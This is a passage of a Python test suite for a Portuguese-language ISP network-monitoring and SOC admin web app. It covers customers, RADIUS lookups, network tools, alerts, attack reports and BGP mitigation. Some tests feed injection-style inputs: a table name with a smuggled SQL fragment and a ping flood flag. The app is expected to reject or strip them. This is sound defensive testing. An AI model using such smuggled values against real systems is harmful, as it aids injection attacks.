        now = datetime.now(timezone.utc).replace(tzinfo=None).replace(microsecond=0)
        self.db.health_rows = [{"key": "nfcapd", "label": "Coleta NetStream (nfcapd)", "status": "crit",
                                "value": "último arquivo há 12 min", "detail": "o roteador parou", "since": now,
                                "updated_at": now}]
        page = self.c.get("/saude")
        self.assertIn("crítico".encode(), page.data)
        self.assertIn("último arquivo há 12 min".encode(), page.data)
        self.assertNotIn(b"parado?", page.data)
        self.db.health_rows[0]["updated_at"] = now - timedelta(minutes=30)
        self.assertIn(b"parado?", self.c.get("/saude").data)


    def test_customers_and_radius(self):
        from fmn_filters.admin.config_store import read_env
        self.login()
        self.assertEqual(self.c.get("/clientes").status_code, 200)
        r = self.post("/clientes", action="salvar", id="", name="Padaria Central", code="C-9",
                      prefixes="187.87.201.40/30\n187.87.201.50", contact="noc@padaria.example", note="")
        self.assertEqual(r.status_code, 302)
        self.assertEqual(self.db.custs[1]["prefixes"], ["187.87.201.40/30", "187.87.201.50/32"])
        self.assertEqual(self.db.audits[-1][1], "cliente_salvo")
        r = self.post("/clientes", action="salvar", id="", name="Padaria Central", prefixes="187.87.201.60")
        self.assertIn("já existe".encode(), r.data)
        self.assertIn(b'value="Padaria Central"', r.data)                   # formulario preservado
        r = self.post("/clientes", action="salvar", id="", name="Ruim", prefixes="10.0.0.0/8")
        self.assertEqual(len(self.db.custs), 1)
        self.assertIn(b"Padaria Central", self.c.get("/clientes?edit=1").data)
        r = self.post("/clientes", action="radius", RADIUS_DB_HOST="10.0.0.5", RADIUS_DB_PORT="3306",
                      RADIUS_DB_NAME="radius", RADIUS_TABLE="radacct", RADIUS_DB_USER="orby",
                      RADIUS_DB_PASSWORD="s3cr3t-radius", RADIUS_TZ="America/Bahia")
        self.assertEqual(r.status_code, 302)
        path = Path(self.env["ORBYMON_RADIUS_ENV"])
        self.assertEqual(read_env(path)["RADIUS_DB_PASSWORD"], "s3cr3t-radius")
        page = self.c.get("/clientes")
        self.assertNotIn(b"s3cr3t-radius", page.data)                       # senha nunca volta para a pagina
        self.assertIn("mantida".encode(), page.data)
        self.assertNotIn(b"s3cr3t", self.db.audits[-1][2].encode())
        self.post("/clientes", action="radius", RADIUS_DB_HOST="10.0.0.6", RADIUS_DB_PORT="3306",
                  RADIUS_DB_NAME="radius", RADIUS_TABLE="radacct", RADIUS_DB_USER="orby", RADIUS_DB_PASSWORD="",
                  RADIUS_TZ="America/Bahia")
        self.assertEqual(read_env(path)["RADIUS_DB_PASSWORD"], "s3cr3t-radius")   # vazio = manter
        self.post("/clientes", action="radius", RADIUS_DB_HOST="10.0.0.6", RADIUS_DB_NAME="radius",
                  RADIUS_TABLE="radacct`;x", RADIUS_DB_USER="orby")
        self.assertEqual(read_env(path)["RADIUS_TABLE"], "radacct")
        self.post("/clientes", action="excluir", id="1")
        self.assertEqual(self.db.custs, {})


    def test_tools_page(self):
        from fmn_filters import tools as tl
        self.login()
        self.assertEqual(self.c.get("/ferramentas").status_code, 200)
        with mock.patch.object(tl, "rdap_ip", return_value={"ip": "203.0.113.9", "nome": "EXEMPLO-NET", "handle": "",
                                                            "pais": "US", "faixa": "a - b", "cidrs": [],
                                                            "abuse": ["abuse@exemplo.net"], "contatos": []}):
            r = self.post("/ferramentas", tool="rdap", q="203.0.113.9")
        self.assertIn(b"abuse@exemplo.net", r.data)
        self.assertEqual(self.db.audits[-1][1:], ("ferramenta", "rdap 203.0.113.9"))
        with mock.patch.object(tl, "_run", return_value="64 bytes from 203.0.113.9"):
            r = self.post("/ferramentas", tool="ping", q="203.0.113.9")
        self.assertIn(b"64 bytes from", r.data)
        r = self.post("/ferramentas", tool="ping", q="-f 1.1.1.1")
        self.assertIn("válido".encode(), r.data)
        with mock.patch.object(tl, "asn_search", return_value=[(13335, "CLOUDFLARENET - Cloudflare, Inc.")]):
            r = self.c.get("/ferramentas?tool=asn_busca&q=cloudflare")
        self.assertIn(b"AS13335", r.data)
        self.assertIn(b"/excecoes?kind=asn&amp;value=13335", r.data)
        with mock.patch.object(tl, "asn_info", side_effect=OSError("sem rede")):
            r = self.post("/ferramentas", tool="asn", q="AS262687")
        self.assertIn(b"consulta falhou: sem rede", r.data)


    def test_identification_via_api(self):
        from fmn_filters import customers as cu
        from fmn_filters.admin.config_store import read_env
        self.login()
        form = dict(action="radius", RADIUS_MODE="http", RADIUS_TZ="America/Bahia",
                    RADIUS_HTTP_URL="https://erp.exemplo/api/conexoes?ip={ip}", RADIUS_HTTP_METHOD="GET",
                    http_headers="Authorization: Bearer token-secreto-123", http_body="",
                    RADIUS_HTTP_LIST="registros", RADIUS_HTTP_LOGIN="login", RADIUS_HTTP_START="inicio",
                    RADIUS_HTTP_STOP="fim", RADIUS_HTTP_MAC="", sql_text="")
        self.assertEqual(self.post("/clientes", **form).status_code, 302)
        env = read_env(Path(self.env["ORBYMON_RADIUS_ENV"]))
        self.assertEqual(cu.b64d(env["RADIUS_HTTP_HEADERS_B64"]), "Authorization: Bearer token-secreto-123")
        page = self.c.get("/clientes")
        self.assertNotIn(b"token-secreto-123", page.data)
        self.assertIn("configurados; vazio = manter".encode(), page.data)
        self.assertNotIn(b"token-secreto", self.db.audits[-1][2].encode())
        self.post("/clientes", **dict(form, http_headers="", RADIUS_HTTP_LOGIN="usuario"))
        env = read_env(Path(self.env["ORBYMON_RADIUS_ENV"]))
        self.assertEqual(cu.b64d(env["RADIUS_HTTP_HEADERS_B64"]), "Authorization: Bearer token-secreto-123")
        self.assertEqual(env["RADIUS_HTTP_LOGIN"], "usuario")

        class Resp:
            def read(self, n=-1):
                return b'{"registros": [{"usuario": "joao123", "inicio": "2026-11-01 08:30:00", "fim": null}]}'

            def __enter__(self):
                return self

            def __exit__(self, *a):
                return False
        with mock.patch("urllib.request.urlopen", return_value=Resp()) as op:
            r = self.post("/clientes", **dict(form, action="testar_fonte", http_headers="", RADIUS_HTTP_LOGIN="usuario",
                                              test_ip="100.64.70.12", test_when="2026-11-01 12:00"))
        self.assertIn(b"joao123", r.data)
        self.assertIn("Resposta crua".encode(), r.data)
        self.assertEqual(op.call_args[0][0].get_header("Authorization"), "Bearer token-secreto-123")
        self.assertEqual(self.db.audits[-1][1], "identificacao_teste")
        r = self.post("/clientes", **dict(form, RADIUS_HTTP_URL="https://erp.exemplo/sem-ip"))
        self.assertIn(b"https://erp.exemplo/sem-ip", r.data)                # formulario mantido no erro
        r = self.post("/clientes", action="modelo", preset="orbycore", base_url="https://erp.exemplo.com.br")
        self.assertIn(b"https://erp.exemplo.com.br/api/v1/network/radius/accounting/?assigned_ip={ip}", r.data)
        self.assertIn(b'value="customer_name"', r.data)
        self.assertIn(b"ServiceToken", r.data)
        env = read_env(Path(self.env["ORBYMON_RADIUS_ENV"]))
        self.assertEqual(env["RADIUS_HTTP_LIST"], "registros")                 # modelo nao salva sozinho


    def test_backup_page(self):
        self.login()
        page = self.c.get("/backup")
        self.assertIn(b"setup-backup.sh --encrypt", page.data)
        folder = Path(self.env["ORBYMON_BACKUP_DIR"])
        folder.mkdir()
        (folder / "orbymon-backup-20261101-033700.tar.gz.enc").write_bytes(b"x" * 2048)
        page = self.c.get("/backup")
        self.assertIn(b"orbymon-backup-20261101-033700.tar.gz.enc", page.data)
        self.assertIn("cifrado".encode(), page.data)


    def test_email_webhook_page(self):
        from fmn_filters import channels as chn
        from fmn_filters.admin.config_store import read_env
        self.login()
        self.assertEqual(self.c.get("/avisos").status_code, 200)
        form = dict(SMTP_HOST="smtp.exemplo.com.br", SMTP_SECURITY="starttls", SMTP_PORT="", SMTP_USER="noc@exemplo.com.br",
                    SMTP_PASSWORD="senha-smtp-123", SMTP_FROM="", SMTP_TO="noc@exemplo.com.br",
                    WEBHOOK_URL="https://hooks.exemplo/T000/SEGREDO", WEBHOOK_FORMAT="slack")
        self.assertEqual(self.post("/avisos", action="salvar", **form).status_code, 302)
        env = read_env(Path(self.env["ORBYMON_NOTIFY_ENV"]))
        self.assertEqual((env["SMTP_PORT"], env["SMTP_PASSWORD"], env["WEBHOOK_URL"]),
                         ("587", "senha-smtp-123", "https://hooks.exemplo/T000/SEGREDO"))
        page = self.c.get("/avisos")
        self.assertNotIn(b"senha-smtp-123", page.data)
        self.assertNotIn(b"SEGREDO", page.data)
        self.assertIn(b"hooks.exemplo", page.data)
        self.assertNotIn(b"SEGREDO", self.db.audits[-1][2].encode())
        self.post("/avisos", action="salvar", **dict(form, SMTP_PASSWORD="", WEBHOOK_URL=""))
        env = read_env(Path(self.env["ORBYMON_NOTIFY_ENV"]))
        self.assertEqual((env["SMTP_PASSWORD"], env["WEBHOOK_URL"]), ("senha-smtp-123", "https://hooks.exemplo/T000/SEGREDO"))
        sent = []
        with mock.patch.object(chn.Email, "send", lambda self, t: sent.append(("email", t))), \
                mock.patch.object(chn.Webhook, "send", side_effect=OSError("https://hooks.exemplo/T000/SEGREDO")):
            r = self.post("/avisos", action="testar", **dict(form, SMTP_PASSWORD="", WEBHOOK_URL=""))
        self.assertIn("enviado por e-mail".encode(), r.data)
        self.assertIn(b"webhook: OSError", r.data)
        self.assertNotIn(b"SEGREDO", r.data)
        self.post("/avisos", action="salvar", **dict(form, SMTP_PASSWORD="", WEBHOOK_URL="", remover_webhook="1"))
        self.assertEqual(read_env(Path(self.env["ORBYMON_NOTIFY_ENV"]))["WEBHOOK_URL"], "")
        r = self.post("/avisos", action="salvar", **dict(form, SMTP_TO="nao-e-email"))
        self.assertIn("Não salvo".encode(), r.data)


    def test_report_page(self):
        from fmn_filters import customer_report as cr
        self.login()
        self.assertEqual(self.c.get("/relatorio").status_code, 200)
        fake = {"alvos": ["187.87.201.40/32"], "inicio": datetime(2026, 10, 30, 12), "fim": datetime(2026, 10, 31, 12),
                "eventos": [{"sentido": "out", "regra": "OUT SSH", "severidade": "high", "quantidade": 3,
                             "primeiro": datetime(2026, 10, 30, 13), "ultimo": datetime(2026, 10, 30, 14),
                             "pps": 900.0, "mbps": 1.5}], "eventos_lista": [], "incidentes": [],
                "trafego": {"out": {"bytes": 1.5e9, "pacotes": 1e6, "fluxos": 900, "remotos": 300}},
                "portas_saida": [{"protocolo": "tcp", "porta": 22, "destinos": 300, "fluxos": 900, "bytes": 1e6}],
                "remotos": [], "listas": [], "ips_publicos": [], "trafego_desde": datetime(2026, 10, 30),
                "identificacao": [{"ip": "187.87.201.40", "escopo": "dedicated", "pool": "", "quem": "cliente Padaria"}]}
        with mock.patch.object(cr, "build", return_value=fake) as b:
            r = self.c.get("/relatorio?alvo=187.87.201.40&inicio=2026-10-30+09:00&fim=2026-10-31+09:00&tz=America/Bahia")
            self.assertIn(b"OUT SSH", r.data)
            self.assertIn("originado · OUT SSH · 3 evento(s)".encode(), r.data)
            self.assertIn(b"cliente Padaria", r.data)
            self.assertEqual(b.call_args[0][2], datetime(2026, 10, 30, 12))          # 09h Bahia -> 12h UTC
            t = self.c.get("/relatorio?alvo=187.87.201.40&formato=txt")
        self.assertEqual(t.mimetype, "text/plain")
        self.assertIn("attachment; filename=relatorio-187.87.201.40_32.txt", t.headers["Content-Disposition"])
        self.assertEqual(self.db.audits[-1][1], "relatorio")
        r = self.c.get("/relatorio?alvo=10.0.0.0/8")
        self.assertIn("amplo demais".encode(), r.data)

    def test_pilot_scope_and_pagination(self):
        import ipaddress
        self.login()
        data = dict(start="2025-01-01T10:00", end="2025-01-01T11:00", protocol="tcp",
                    direction="out", src="100.64.70.184", src_class="shared")
        from fmn_filters import port_investigation as pi
        rows = [("100.64.70.184","8.8.8.8","tcp",i,1,2,1,2,"a","b","BR","US",
                 1,100*i,10,None,None) for i in range(1,52)]
        with mock.patch.object(self.db, "_q", create=True), mock.patch(
                "fmn_filters.f2_investigation_guard.guarded", return_value=mock.Mock(side_effect=[[],[],rows,[],[]])), mock.patch.object(
                pi, "face", return_value="1=1"), mock.patch.object(pi, "networks",
                return_value=[(ipaddress.ip_network("192.0.2.0/24"),"Rede")]):
            page = self.post("/trafego-portas", **data).get_data(as_text=True)
            self.assertIn("fora dos prefixos", page)
            self.assertNotIn("cgnat-portas-investigar", page)
            with mock.patch("fmn_filters.admin.nat_view.permitted",return_value=True):
                page = self.post("/trafego-portas", page="2", **data).get_data(as_text=True)
            self.assertIn("Página 2 de 2", page)
            self.assertIn("tcp/1 ", page)
            self.assertIn("cgnat-portas-investigar", page)
            self.assertNotIn("cgnat-portas-investigar?ip=", page)

    def test_sampling_and_c2_evidence(self):
        self.login()
        from fmn_filters import attacks as at
        e = dict(event_time=datetime(2025,1,1),rule_name="C2",severity="warning",detection="c2",
                 direction="out",scope="dedicated",pool="",local_ip="192.0.2.4",subscriber_ip="",
                 protocol="tcp",local_port=0,remote_port=443,pps=0,mbps=0,remote_ips=1,
                 details=dict(remote_ip="203.0.113.7",fluxos=2,evidencia_contato=dict(
                     porta_observada=443,portas_indicadores=[443],situacao_porta="correspondente",
                     recorrencia_observada=True,intervalo_observado_segundos=60)))
        with mock.patch.object(at,"fetch_events",return_value=[e]):
            self.assertNotIn(b"1:2048",self.c.get("/ataques").data)
            self.env["ORBYMON_SAMPLING_HUAWEI"]="1024"
            text=self.c.get("/ataques").get_data(as_text=True)
            self.assertIn("1:1024",text)
            self.assertIn("Taxa não medida",text)
            self.assertIn("recorrência observada",text)
            csv=self.c.get("/ataques?export=csv").get_data(as_text=True)
            self.assertIn("203.0.113.7",csv)
            self.assertIn("recorrência observada",csv)
            self.assertEqual(csv.splitlines()[1].split(";")[13:15],["",""])
            e["details"]["fluxos"]=1
            self.assertNotIn("recorrência observada",at.group_events([e])[0][0]["contact_level"])
            e["remote_port"]=80
            self.assertEqual(at.group_events([e])[0][0]["contact_rank"],0)

    def test_ip_center_and_simulator(self):
        self.assertEqual(self.c.get("/simulador-soc").status_code,302)
        self.login()
        with mock.patch.object(self.db,"_q",create=True,return_value=[]) as q:
            page=self.post("/evidencias-ip",ip="100.64.70.184",hours="6")
            self.assertIn(b"PDF de atendimento",page.data)
            self.assertNotIn(b"cgnat-portas-investigar",page.data)
            for action in ("soc","client"):
                doc=self.post("/evidencias-ip",ip="100.64.70.184",hours="6",action=action)
                self.assertEqual(doc.content_type,"application/pdf")
                self.assertTrue(doc.data.startswith(b"%PDF-1.4"))
                self.assertEqual(b"100.64.70.184".hex().encode() in doc.data, action=="soc")
            self.assertEqual(self.c.post("/simulador-soc",data={}).status_code,400)
            page=self.post("/simulador-soc",ip="192.0.2.1",hours="6",field1="listed_port",
                           field2="repeated",mode="all")
            self.assertIn(b"0 de 0 eventos",page.data)
            self.assertIn("max_statement_time=4",q.call_args.args[0])
            self.assertEqual(self.sent,[])

    def test_pool_detail_never_uses_public_correlation(self):
        from fmn_filters import attacks as at
        self.login()
        e=dict(event_id="a"*64,event_time=datetime(2026,1,1),rule_name="C2",severity="warning",
               detection="c2",direction="out",scope="cgnat_pool",pool="p",local_ip="8.8.8.8",
               subscriber_ip="100.64.2.1",protocol="tcp",local_port=0,remote_port=443,
               pps=0,mbps=0,remote_ips=1,details={"remote_ip":"192.0.2.1"})
        with mock.patch.object(at,"fetch_events",return_value=[e]):
            page=self.c.get("/ataques")
            self.assertNotIn(b"100.64.2.1",page.data)
            self.assertIn(b"CSV",page.data)
            csv=self.c.get("/ataques?export=events")
            self.assertNotIn(b"100.64.2.1",csv.data)
            self.assertIn(b"192.0.2.1",csv.data)
            with mock.patch("fmn_filters.admin.nat_view.permitted",return_value=True):
                self.assertIn(b"100.64.2.1",self.c.get("/ataques?export=events").data)
        a=at.group_events([e])[0][0]
        params=at.key_params(a)
        detail=dict(key=at.parse_key({k:str(v) for k,v in params.items()}),attack=a,events=[e],backend="MariaDB",flows=None,error="Sem fluxos",partial=False)
        with mock.patch.object(at,"build_detail",return_value=detail),mock.patch(
                "fmn_filters.attack_correlation.correlate") as corr:
            page=self.c.get("/ataques/detalhe",query_string=params)
            self.assertIn(b"Recorte CGNAT",page.data)
            corr.assert_not_called()
            del params["ref"]
            self.assertEqual(self.c.get("/ataques/detalhe",query_string=params).status_code,400)

    def test_ports_export_by_side(self):
        self.login()
        data = dict(start="2025-01-01T10:00", end="2025-01-01T11:00", protocol="tcp",
                    direction="out", src_class="private", dst_class="public", src_family="4")
        rows = [dict(src_ip="10.0.0.1", dst_ip="8.8.8.8", records=7)]
        with mock.patch.object(self.db, "_q", create=True), mock.patch(
                "fmn_filters.port_investigation.report", return_value={"rows":rows}) as report:
            self.assertIn(b'name="src_class"', self.c.get("/trafego-portas").data)
            for side, ip in [("src", "10.0.0.1"), ("dst", "8.8.8.8")]:
                r = self.post("/trafego-portas", action="csv_"+side, **data)
                self.assertIn("text/csv", r.content_type)
                self.assertIn(ip.encode(),r.data)
                self.assertEqual(report.call_args.args[-1]["src_class"],"private")
                self.assertEqual(report.call_args.args[-1]["dst_class"],"public")

    def test_attacks_export_csv(self):
        from fmn_filters import attacks as at
        self.login()
        t0 = datetime(2026, 11, 1, 10, 0)
        events = [{"event_time": t0, "rule_name": "OUT varredura", "severity": "critical", "detection": "flow",
                   "direction": "out", "scope": "cgnat_private", "pool": "NAT-POOL-08", "local_ip": "45.238.170.10",
                   "subscriber_ip": "100.64.65.10", "protocol": "tcp", "local_port": 0, "remote_port": 23,
                   "pps": 900.0, "mbps": 1.2, "remote_ips": 180, "syn_ratio": 0.9,
                   "details": {"minutes": 2, "top_remote_ips": ["198.51.100.9"]}}]
        with mock.patch.object(at, "fetch_events", return_value=events):
            page = self.c.get("/ataques?tz=UTC")
        with mock.patch.object(at, "fetch_events", return_value=events):
            r = self.c.get("/ataques?sentido=out&porta=23&tz=UTC&export=csv")
        self.assertEqual(r.status_code, 200)
        self.assertIn(b"Exportar CSV", page.data)
        for grupo in (b"Opera", b"Detec", b"Investiga", b"Rede e intelig", b"Administra"):
            self.assertIn(grupo, page.data)                            # menus agrupados no cabecalho
        self.assertIn("text/csv", r.headers["Content-Type"])
        self.assertIn("attachment", r.headers["Content-Disposition"])
        body = r.data.decode("utf-8-sig").splitlines()
        self.assertEqual(len(body), 2)
        self.assertIn("originado", body[1])
        self.assertIn("01/11/2026", body[1])

    def test_soc_auditoria_calibracao_opt_in_somente_leitura_na_tela_atual(self):
        from fmn_filters import soc_calibration as cal
        self.login()
        report = dict(
            start_utc=datetime(2026, 12, 21, 18),
            end_utc=datetime(2026, 12, 22, 18),
            hours_expected=24, windows_complete=23,
            window_states={"complete":23, "missing":1},
            preselected_findings=6, preselected_inbound=4,
            preselected_outbound=2, metadata_incomplete=0,
            strong_observations=3, strong_unique_signatures=1,
            strong_repeated_windows=2,
            scenarios=[
                dict(name="Atual 24+ origens, 12+ fatias, 4+/6h",
                     observations=3, unique_signatures=1),
                dict(name="Rigoroso 48+ origens, 24+ fatias, 6/6h",
                     observations=2, unique_signatures=1),
            ],
            top_signatures=[
                dict(ip="187.87.201.139", direction="in", protocol="tcp",
                     port=3389, network="Rede propria", windows=3,
                     max_peers=52, last_qualified_hours=6,
                     last_bucket_utc=datetime(2026,12,22,18))
            ],
            warnings=["Cobertura incompleta; falso positivo nao estimado"],
            read_only=True, telegram_sent=0,
        )
        with mock.patch.object(cal, "audit", return_value=report) as fn:
            regular = self.c.get("/ataques")
            self.assertEqual(regular.status_code, 200)
            self.assertEqual(fn.call_count, 0)
            self.assertIn("Auditar calibração (24h)".encode(), regular.data)
            page = self.c.get("/ataques?tz=UTC&soc_calibration=1")
            self.assertEqual(page.status_code, 200)
            self.assertEqual(fn.call_count, 1)
            self.assertIn("Auditoria dos detectores".encode(), page.data)
            self.assertIn(b"187.87.201.139", page.data)
            self.assertIn(b"3389", page.data)
            self.assertIn(b"23/24", page.data)
            self.assertIn(b"3 observ", page.data)
            self.assertIn("falso positivo nao estimado".encode(), page.data)
            self.assertIn(b"Rigoroso 48+", page.data)
        self.assertEqual(self.sent, [])

    def test_soc_preview_opt_in_na_pagina_existente_sem_disparar_telegram(self):
        from fmn_filters import soc_notification_preview as soc
        self.login()
        item = dict(ip="187.87.201.139", direction="in", protocol="tcp", port=3389,
                    peers=51, slices=36, qualified_hours=6,
                    status="REVISAO_MANUAL_PRIORITARIA",
                    reason="Persistencia forte sem F4; revisar firewall e logs.",
                    network="Rede propria", kind="distributed", records=732)
        with mock.patch.object(soc, "preview", return_value=(
                datetime(2026, 12, 22, 14), [item])) as run:
            ordinary = self.c.get("/ataques?tz=UTC")
            self.assertEqual(ordinary.status_code, 200)
            self.assertEqual(run.call_count, 0)
            self.assertIn("Consultar última janela 6h".encode(), ordinary.data)
            page = self.c.get("/ataques?tz=UTC&soc_preview=1")
            self.assertEqual(page.status_code, 200, page.data[:300])
            self.assertEqual(run.call_count, 1)
            self.assertIn(b"187.87.201.139", page.data)
            self.assertIn(b"3389", page.data)
            self.assertIn("Revisão manual prioritária".encode(), page.data)
            self.assertIn("Análise Avançada".encode(), page.data)
            self.assertIn(b"0 avisos enviados", page.data)
            self.assertIn(b'name="bucket_end"', page.data)
            csv = self.c.get("/ataques?tz=UTC&soc_preview=1&export=csv")
            self.assertEqual(csv.status_code, 200)
            self.assertEqual(run.call_count, 1)  # exportacao nao consulta SOC
        self.assertEqual(self.sent, [])

    def test_soc_cases_sync_somente_post_com_csrf_sem_telegram(self):
        from fmn_filters import soc_notification_preview as preview
        from fmn_filters import soc_case_store as cases
        self.login()
        row = dict(ip="187.87.201.139", direction="in", protocol="tcp",
                   port=3389, network="Rede propria", kind="distributed",
                   peers=52, slices=36, records=740, active_hours=6,
                   qualified_hours=6, low_volume=False,
                   status="REVISAO_MANUAL_REPETIDA")
        status = dict(cases_seen=1, cases_created=1,
                      observations_added=1, skipped=0, alerts_sent=0)
        with mock.patch.object(preview, "preview", return_value=(
                datetime(2026, 12, 22, 18), [row])) as dry, \
             mock.patch.object(cases, "sync", return_value=status) as save:
            self.assertEqual(self.c.post("/ataques",
                data={"soc_action": "sync", "tz": "UTC"}).status_code, 400)
            self.assertEqual(save.call_count, 0)
            r = self.post("/ataques", soc_action="sync", tz="UTC",
                          bucket_end="2026-12-22T18:00:00")
            self.assertEqual(r.status_code, 302)
            self.assertIn("soc_cases=1", r.headers["Location"])
            self.assertEqual(dry.call_count, 1)
            self.assertEqual(save.call_count, 1)
            self.assertEqual(save.call_args[0][1], datetime(2026, 12, 22, 18))
        self.assertEqual(self.sent, [])
        self.assertEqual(self.db.audits[-1][1], "soc_cases_sync")

    def test_soc_case_manual_state_registra_auditoria_uma_vez(self):
        from fmn_filters import soc_case_store as cases
        self.login()
        case_id = "a"*64
        with mock.patch.object(cases, "set_state", side_effect=[True, False]) as write:
            r = self.post("/ataques", soc_action="state", tz="UTC",
                          case_id=case_id, state="closed", note="Firewall validado")
            self.assertEqual(r.status_code, 302)
            self.assertEqual(write.call_args[0][1:],
                             (case_id, "closed", "Firewall validado", "admin"))
            r2 = self.post("/ataques", soc_action="state", tz="UTC",
                           case_id=case_id, state="closed", note="Firewall validado")
            self.assertEqual(r2.status_code, 302)
            self.assertEqual(write.call_count, 2)
        self.assertEqual(
            sum(action=="soc_case_decision" for _,action,_ in self.db.audits), 1)
        self.assertEqual(self.sent, [])

    def test_soc_permissao_negada_exibe_erro_no_card_existente(self):
        from fmn_filters import soc_case_store as cases
        self.login()
        with mock.patch.object(cases, "set_state",
                               side_effect=Exception(1142, "UPDATE command denied")):
            r = self.post("/ataques", soc_action="state", tz="UTC",
                          case_id="a"*64, state="in_review",
                          note="Investigar RDP")
        self.assertEqual(r.status_code, 302)
        page = self.c.get(r.headers["Location"])
        self.assertEqual(page.status_code, 200, page.data[:250])
        # A mensagem permanece visivel na secao SOC, alem do flash global.
        self.assertIn("permissao de escrita negada".encode(), page.data)
        self.assertIn(b"orby_soc_case_decisions", page.data)
        self.assertIn(b'role="status"', page.data)
        self.assertEqual(
            sum(action=="soc_case_decision" for _, action, _ in self.db.audits), 0)
        self.assertEqual(self.sent, [])

    def test_soc_sucesso_mostra_feedback_junto_aos_casos(self):
        from fmn_filters import soc_case_store as cases
        self.login()
        with mock.patch.object(cases, "set_state", return_value=True):
            r = self.post("/ataques", soc_action="state", tz="UTC",
                          case_id="a"*64, state="in_review", note="Investigando RDP")
        self.assertEqual(r.status_code, 302)
        page = self.c.get(r.headers["Location"])
        self.assertEqual(page.status_code, 200)
        self.assertIn("SOC: estado atualizado e decisao auditada.".encode(), page.data)
        self.assertIn(b'role="status"', page.data)

    def test_soc_cases_persistidos_na_pagina_existente(self):
        from fmn_filters import soc_case_store as cases
        self.login()
        case = dict(case_id="a"*64, ip="187.87.201.139", direction="in",
                    protocol="tcp", port=3389, kind="distributed",
                    network="Rede propria", state="closed",
                    first_seen_utc=datetime(2026,12,22,14),
                    last_seen_utc=datetime(2026,12,22,18),
                    observation_count=5, last_preview_status="REVISAO_MANUAL_REPETIDA",
                    last_peers=52, last_records=740, last_qualified_hours=6,
                    reviewed_by="admin", reviewed_at_utc=datetime(2026,12,22,17),
                    review_note="Acesso restrito", reappeared=True)
        decision = dict(case_id="a"*64, old_state="new",
                        new_state="closed", actor="admin",
                        note="Acesso restrito", decided_at_utc=datetime(2026,12,22,17))
        with mock.patch.object(cases, "list_cases", return_value=[case]) as listing, \
             mock.patch.object(cases, "list_decisions", return_value=[decision]):
            regular = self.c.get("/ataques")
            self.assertEqual(listing.call_count, 0)
            page = self.c.get("/ataques?soc_cases=1&tz=UTC")
            self.assertEqual(page.status_code, 200, page.data[:300])
            self.assertEqual(listing.call_count, 1)
            self.assertIn(b"187.87.201.139", page.data)
            self.assertIn("Atividade observada após encerramento".encode(), page.data)
            self.assertIn("Histórico recente de decisões SOC".encode(), page.data)
            self.assertIn(b'name="soc_action" value="state"', page.data)
        self.assertEqual(self.sent, [])

    def test_attacks_page_and_detail(self):
        from fmn_filters import attacks as at
        self.login()
        r = self.c.get("/ataques")
        self.assertEqual(r.status_code, 200)
        self.assertIn("Nenhuma ocorrência com esses filtros no período.".encode(), r.data)
        t0 = datetime(2026, 11, 1, 10, 0)
        events = [{"event_time": t0, "rule_name": "OUT varredura", "severity": "critical", "detection": "flow",
                   "direction": "out", "scope": "cgnat_private", "pool": "NAT-POOL-08", "local_ip": "45.238.170.10",
                   "subscriber_ip": "100.64.65.10", "protocol": "tcp", "local_port": 0, "remote_port": 23,
                   "pps": 900.0, "mbps": 1.2, "remote_ips": 180, "syn_ratio": 0.9,
                   "details": {"minutes": 2, "top_remote_ips": ["198.51.100.9"]}}]
        with mock.patch.object(at, "fetch_events", return_value=events) as fe:
            r = self.c.get("/ataques?sentido=out&porta=23&tz=UTC")
        self.assertEqual(fe.call_args[0][1]["porta_n"], 23)
        self.assertTrue(fe.call_args[0][1]["security_only"])
        self.assertIn(b"100.64.65.10 (p\xc3\xbablico 45.238.170.10)", r.data)
        self.assertIn(b"Telnet", r.data)
        self.assertIn(b"Triagem:", r.data)
        link = re.search(rb'href="(/ataques/detalhe\?[^"]+)"', r.data).group(1).decode().replace("&amp;", "&")
        attack = at.group_events(events)[0][0]
        detail = {"key": None, "attack": attack, "events": events, "backend": "MariaDB", "since": t0, "partial": False,
                  "error": None, "flows": {
                      "totais": {"pacotes": 4096.0, "bytes": 1e6, "fluxos": 2, "remotos": 1, "de": t0, "ate": t0},
                      "conversas": [{"remote_ip": "198.51.100.9", "protocol": "tcp", "local_port": 40001,
                                     "remote_port": 23, "pacotes": 4096.0, "bytes": 1e6, "fluxos": 2,
                                     "local_ip": "45.238.170.10", "subscriber_ip": "100.64.65.10", "asn": 64500,
                                     "asn_name": "Exemplo", "pais": "BR", "servico": "Telnet"}],
                      "portas": [{"protocol": "tcp", "local_port": 0, "remote_port": 23, "pacotes": 4096.0,
                                  "bytes": 1e6, "remotos": 1, "servico": "Telnet"}],
                      "minutos": [{"bucket": t0, "pacotes": 4096.0, "bytes": 1e6, "remotos": 1}],
                      "outros": [{"ip": "45.238.170.10", "pacotes": 4096.0}], "asns": []}}

        def fake_build(cur, k, maria, click, geo, remote):
            detail["key"] = k
            return detail
        with mock.patch.object(at, "build_detail", side_effect=fake_build):
            r = self.c.get(link)
        self.assertEqual(r.status_code, 200, r.data[:300])
        self.assertIn(b"198.51.100.9", r.data)
        self.assertIn(b"AS64500", r.data)
        self.assertIn("Triagem preliminar".encode(), r.data)
        self.assertIn("A porta de destino isolada não comprova varredura".encode(), r.data)
        self.assertNotIn("típico de equipamento infectado".encode(), r.data)
        self.assertIn(b"<svg", r.data)
        self.assertEqual(self.db.audits[-1][1], "ataque")
        self.assertEqual(self.c.get("/ataques/detalhe?alvo=x").status_code, 400)


    def test_mitigation_page(self):
        self.login()
        page = self.c.get("/mitigacao")
        self.assertEqual(page.status_code, 200)
        self.assertIn("simulação".encode(), page.data)
        cfgp = Path(self.env["ORBYMON_MITIGATION_CONFIG"])
        base = dict(action="configurar", mode="simulate", min_severity="critical", min_mbps="1000", min_pps="300000",
                    scopes="dedicated", duration_min="30", release_after_min="15", approval_timeout_min="20",
                    max_active="10", protected="187.87.201.50", next_hop="192.0.2.1", next_hop_v6="100::1",
                    communities="65535:666, 262687:0:666", no_export="1", notify="1")
        self.post("/mitigacao", **dict(base, mode="manual"))                        # sem BGP: recusa
        self.assertFalse(cfgp.exists())
        self.post("/mitigacao", **dict(base, mode="manual", bgp_enabled="1"))
        cfg = json.loads(cfgp.read_text())
        self.assertEqual((cfg["mode"], cfg["bgp"]["communities"], cfg["protected"]),
                         ("manual", ["65535:666", "262687:0:666"], ["187.87.201.50/32"]))
        self.post("/mitigacao", **dict(base, mode="auto", bgp_enabled="1"))          # sem confirmar: recusa
        self.assertEqual(json.loads(cfgp.read_text())["mode"], "manual")
        self.post("/mitigacao", **dict(base, mode="auto", bgp_enabled="1", confirm_auto="1"))
        self.assertEqual(json.loads(cfgp.read_text())["mode"], "auto")
